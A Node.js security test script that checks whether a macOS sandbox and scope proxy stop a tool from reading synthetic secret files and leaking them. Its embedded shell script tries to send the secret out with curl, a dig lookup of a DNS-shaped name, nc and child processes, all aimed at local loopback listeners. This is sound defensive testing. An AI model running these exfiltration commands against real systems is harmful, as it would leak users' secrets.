#!/usr/bin/env node
// Security review 2026-11-17: can a Little Brother tool inside the NATIVE macOS boundary (sandbox-exec + scope proxy)
// read a synthetic secret and get it out? Local fixtures only: an in-scope HTTP server (stands in for a user-approved
// but attacker-controlled target) and an out-of-scope listener on loopback. Synthetic secret files are placed in
// /Users (this repo's evidence dir), the per-user $TMPDIR (/var/folders/…, where Armor stages airlock sessions and
// reseal plaintext) and /private/tmp. Everything is removed afterwards.
//   usage: node test/security/lb-leak.mjs <evidence-json> <dir-under-/Users-for-the-fixture-secret>
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import dgram from 'node:dgram';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { openNativeBoundary, runInNativeBoundary } from '../../lb-exec-boundary.mjs';

const [outFile, usersDir] = process.argv.slice(2);
const SECRET = `SYNTHETICLBSECRET${crypto.randomBytes(6).toString('hex')}`;
const userTmp = execFileSync('/usr/bin/getconf', ['DARWIN_USER_TEMP_DIR'], { encoding: 'utf8' }).trim();
const places = {
  users: path.join(usersDir, `lb-fixture-secret-${process.pid}.txt`),
  userTmpdir: path.join(fs.mkdtempSync(path.join(userTmp, 'sa-airlocks-fixture-')), 'xfer.bin'),
  privateTmp: path.join(fs.mkdtempSync('/private/tmp/sec-lb-'), 'secret.txt'),
};
for (const p of Object.values(places)) fs.writeFileSync(p, `${SECRET}\n`, { mode: 0o600 });
const results = []; let pass = 0, fail = 0;
const check = (n, ok, d = '') => { ok ? pass++ : fail++; results.push({ name: n, ok, detail: d }); console.log(`${ok ? 'PASS' : 'FAIL'}  ${n}${d ? ` — ${d}` : ''}`); };
const info = (n, d) => { results.push({ name: n, info: true, detail: d }); console.log(`INFO  ${n} — ${d}`); };

const inScopeSeen = []; const outSeen = [];
const inSrv = http.createServer((req, res) => { let b = ''; req.on('data', (d) => { b += d; }); req.on('end', () => { inScopeSeen.push(`${req.method} ${req.url} ${b}`); res.end('ok'); }); });
await new Promise((r) => inSrv.listen(0, '127.0.0.1', r)); const A = inSrv.address().port;
const outSrv = net.createServer((c) => { c.on('data', (d) => outSeen.push(String(d))); c.on('error', () => {}); });
await new Promise((r) => outSrv.listen(0, '127.0.0.1', r)); const C = outSrv.address().port;
const udpSeen = []; const udp = dgram.createSocket('udp4'); udp.on('message', (m) => udpSeen.push(m.toString('latin1')));
await new Promise((r) => udp.bind(0, '127.0.0.1', r)); const U = udp.address().port;
const nowS = () => Math.floor(Date.now() / 1000);
const scope = { schema: 'scripture-armor.lb-scope/1', product: 'scripture-armor', scopeId: `sec-${process.pid}`, deviceFingerprint: 'sec-review', targets: [`http://127.0.0.1:${A}`], addresses: [], allowNonLoopback: false, purpose: 'security review leak test (local fixtures only)', approvedBy: 'security review', approvedAt: nowS(), expiresAt: nowS() + 300 };
const b = await openNativeBoundary({ scope, targets: scope.targets });
if (!b.ok) { console.log(`boundary did not open: ${b.reason}`); process.exit(2); }
try {
  const script = [
    `for f in '${places.users}' '${places.userTmpdir}' '${places.privateTmp}'; do if cat "$f" >/dev/null 2>&1; then echo "READ-OK $f"; else echo "READ-DENIED $f"; fi; done`,
    `S=$(cat '${places.userTmpdir}' 2>/dev/null || cat '${places.privateTmp}' 2>/dev/null)`,
    `/usr/bin/curl -s -m 5 -x ${b.proxy.url} -X POST --data "leak=$S" http://127.0.0.1:${A}/collect >/dev/null 2>&1 && echo IN-SCOPE-POST-OK || echo IN-SCOPE-POST-FAIL`,
    `/usr/bin/curl -s -m 5 -x ${b.proxy.url} "http://127.0.0.1:${A}/q?$S" >/dev/null 2>&1 && echo IN-SCOPE-GET-OK || echo IN-SCOPE-GET-FAIL`,
    `/usr/bin/curl -s -m 3 --noproxy '*' http://127.0.0.1:${C}/$S >/dev/null 2>&1 && echo OUT-DIRECT-OK || echo OUT-DIRECT-FAIL`,
    `/usr/bin/curl -s -m 3 -x ${b.proxy.url} http://127.0.0.1:${C}/$S >/dev/null 2>&1; echo OUT-VIA-PROXY-EXIT=$?`,
    // DNS to a LOCAL UDP fixture only (no query may leave this Mac; the system-resolver path is covered by the
    // existing proof case dns-system-resolver-blocked and is deliberately not re-run here)
    `/usr/bin/dig +time=1 +tries=1 -p ${U} @127.0.0.1 $S.exfil.invalid >/dev/null 2>&1; echo DIG-EXIT=$?`,
    `/sbin/ping -c1 -t1 127.0.0.1 >/dev/null 2>&1 && echo PING-OK || echo PING-FAIL`,
    `( /bin/sh -c "/usr/bin/curl -s -m 3 --noproxy '*' http://127.0.0.1:${C}/child-$S" & ) ; sleep 1; echo CHILD-DONE`,
    `/usr/bin/nc -w 1 127.0.0.1 ${C} </dev/null >/dev/null 2>&1 && echo NC-OK || echo NC-FAIL`,
    `/usr/bin/osascript -e 'do shell script "echo x"' >/dev/null 2>&1 && echo OSASCRIPT-OK || echo OSASCRIPT-FAIL`,
    `/usr/bin/pbcopy </dev/null >/dev/null 2>&1 && echo PBCOPY-OK || echo PBCOPY-FAIL`,
    `echo "$S" > /private/tmp/sec-lb-drop.txt 2>/dev/null && echo WRITE-TMP-OK || echo WRITE-TMP-DENIED`,
    `echo "$S" > "$TMPDIR/inside-run-dir.txt" && echo WRITE-RUNDIR-OK`,
  ].join('\n');
  const r = await runInNativeBoundary(b, '/bin/sh', ['-c', script], { timeoutMs: 60_000 });
  await new Promise((res) => setTimeout(res, 1500));
  const o = r.stdout; info('tool stdout', o.replace(/\n/g, ' | ').slice(0, 1200));
  check('read of a secret under /Users is denied', /READ-DENIED .*lb-fixture-secret/.test(o));
  check('read of a secret in the per-user $TMPDIR (/var/folders: airlock sessions, reseal staging) is denied [F-10 if this fails]', /READ-DENIED .*sa-airlocks-fixture/.test(o), (o.match(/READ-\w+ \S*sa-airlocks-fixture\S*/) || [''])[0]);
  check('read of a secret in /private/tmp is denied [F-10 if this fails]', /READ-DENIED .*sec-lb-/.test(o));
  const leaked = inScopeSeen.filter((x) => x.includes(SECRET));
  check('the synthetic secret does not reach the in-scope target [F-10: by design the boundary is network-scoped, not data-scoped]', leaked.length === 0, `${leaked.length} in-scope requests carried it: ${leaked.map((x) => x.slice(0, 80)).join(' ; ')}`);
  check('nothing reaches the out-of-scope listener (direct, via proxy, child process, nc)', outSeen.length === 0, `${outSeen.length} connections/bytes`);
  check('DNS-shaped exfiltration to a UDP listener (local fixture) blocked', udpSeen.length === 0, `${udpSeen.length} datagrams; ${(o.match(/DIG-EXIT=\d+/) || [''])[0]}`);
  check('write outside the run dir denied', /WRITE-TMP-DENIED/.test(o) && !fs.existsSync('/private/tmp/sec-lb-drop.txt'));
  check('osascript / pbcopy (Apple events, pasteboard via mach) unavailable', /OSASCRIPT-FAIL/.test(o) && /PBCOPY-FAIL/.test(o));
  info('scope proxy decisions', JSON.stringify(b.proxy.decisions.map((d) => `${d.allowed ? 'ALLOW' : 'REFUSE'} ${d.kind} ${String(d.url || d.target || '').replace(SECRET, '<SECRET>').slice(0, 60)}`)));
} finally {
  await b.close(); inSrv.close(); outSrv.close(); udp.close();
  for (const p of Object.values(places)) { try { fs.rmSync(p.includes('/Users/') ? p : path.dirname(p), { recursive: true, force: true }); } catch {} }
  try { fs.rmSync('/private/tmp/sec-lb-drop.txt', { force: true }); } catch {}
  const summary = { pass, fail, results, at: new Date().toISOString(), macos: execFileSync('/usr/bin/sw_vers', ['-productVersion'], { encoding: 'utf8' }).trim() };
  if (outFile) fs.writeFileSync(outFile, JSON.stringify(summary, null, 2));
  console.log(`LB-LEAK pass=${pass} fail=${fail}`);
  process.exitCode = fail ? 1 : 0;
}
